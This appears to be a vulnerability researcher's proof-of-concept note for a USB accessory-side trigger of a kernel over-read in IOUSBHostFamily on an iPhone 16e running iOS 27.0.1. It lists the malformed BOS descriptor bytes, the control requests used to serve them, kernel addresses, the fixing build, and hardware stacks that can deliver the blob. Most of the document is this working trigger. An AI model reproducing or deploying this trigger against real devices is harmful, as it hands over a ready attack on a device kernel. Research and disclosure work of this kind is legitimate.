# BOS platform-capability trigger (lead 28)

Accessory-side blob that drives the platform-capability UUID compare in
`IOUSBHostFamily` past the end of the descriptor cache entry.

- Target: iPhone 16e (`iPhone17,5`, `t8140` / A18, `AiPhone`, UDID `<DEVICE_UDID_16E>`), iOS 27.0.1 / build `24A446`, `com.apple.iokit.IOUSBHostFamily`
  `0xfffffff00a6287cc` (finder), cache entry allocated in
  `com.apple.driver.usb.AppleUSBCommon` `0x9ad2460`.
- Fixed in `24C5037i`/`24C5058a` at `0xa6af390` by rejecting `bLength < 0x14`
  before the compare.
- Receipt: `results/guard_a446_c5037i_triage_2026-12-15.md` §1.

## Blob

`python3 lab/usb/bos_trigger.py`

```
05 0f 1f 00 04            BOS header, wTotalLength 31, 4 caps
07 10 02 00 00 00 00      USB 2.0 extension
07 10 02 00 00 00 00      USB 2.0 extension
07 10 02 00 00 00 00      USB 2.0 extension
05 10 05 00 00            platform capability, bLength 5, subtype 5, last
```

`wTotalLength` 31 allocates a `0x20` zone block. The finder compares 16 bytes
at `cap+4` = `[30, 46)`, so 14 bytes leave the block.

`--self-test` asserts the layout, the offsets, the block rounding and that the
`24C5058a` guard (`bLength < 0x14`) rejects the blob.

## Serving it

The blob must be returned for `GET_DESCRIPTOR(BOS)`:

```
bmRequestType 0x80  bRequest 0x06  wValue 0x0F00  wIndex 0  wLength 5   -> header
bmRequestType 0x80  bRequest 0x06  wValue 0x0F00  wIndex 0  wLength 31  -> blob
```

Any stack that lets you override the BOS descriptor works: Facedancer
(RP2040/RP2350), TinyUSB with a BOS callback, or a bare-metal device stack.
The iPhone 16e is the USB **host** here, so the blob is served by the accessory
plugged into its USB-C port, not by this Mac.

## What a run can and cannot show

- Can show `[O]`: the phone issues the two BOS requests and the retrieval path
  runs. Log the requests on the accessory side.
- Cannot show on a retail unit: the over-read itself. The 14 bytes land in the
  neighbouring zone block, so there is no fault without KASan. A crash is only
  expected on a development kernel with KASan enabled, where the report should
  name `IOUSBHostFamily` `0xa6287cc` reading past a 32-byte allocation.
- The control case `--emit-conformant` uses `bLength 0x14`, which produces no
  over-read and is accepted by both builds.
